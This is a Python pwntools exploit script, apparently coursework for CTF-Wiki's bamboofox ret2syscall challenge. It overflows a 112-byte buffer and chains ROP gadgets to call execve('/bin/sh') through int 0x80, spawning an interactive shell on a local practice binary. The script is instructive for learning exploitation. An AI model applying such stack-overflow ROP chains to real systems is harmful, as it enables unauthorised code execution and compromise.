#!/usr/bin/env python3
"""
实验 2A - ret2syscall
题目：bamboofox-ret2syscall / rop（CTF-Wiki basic-rop）
原理：NX 开启、无 system 可用，改为构造 execve("/bin/sh", 0, 0) 系统调用：
      eax=0xb, ebx=binsh, ecx=0, edx=0，然后 int 0x80。
保护：No canary / NX enabled / No PIE(0x08048000)
偏移：返回地址偏移 112 字节
"""
from pwn import *
from common import binary

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

POP_EAX_RET = 0x080BB196
POP_EDX_ECX_EBX_RET = 0x0806EB90
INT_0x80 = 0x08049421
BINSH = 0x080BE408


def main():
    io = process(binary("rop"))
    payload = flat(
        [
            b"A" * 112,
            p32(POP_EAX_RET),
            p32(0xB),
            p32(POP_EDX_ECX_EBX_RET),
            p32(0),  # edx
            p32(0),  # ecx
            p32(BINSH),  # ebx
            p32(INT_0x80),
        ]
    )
    log.info("payload length = %d", len(payload))
    io.sendline(payload)
    io.interactive()


if __name__ == "__main__":
    main()
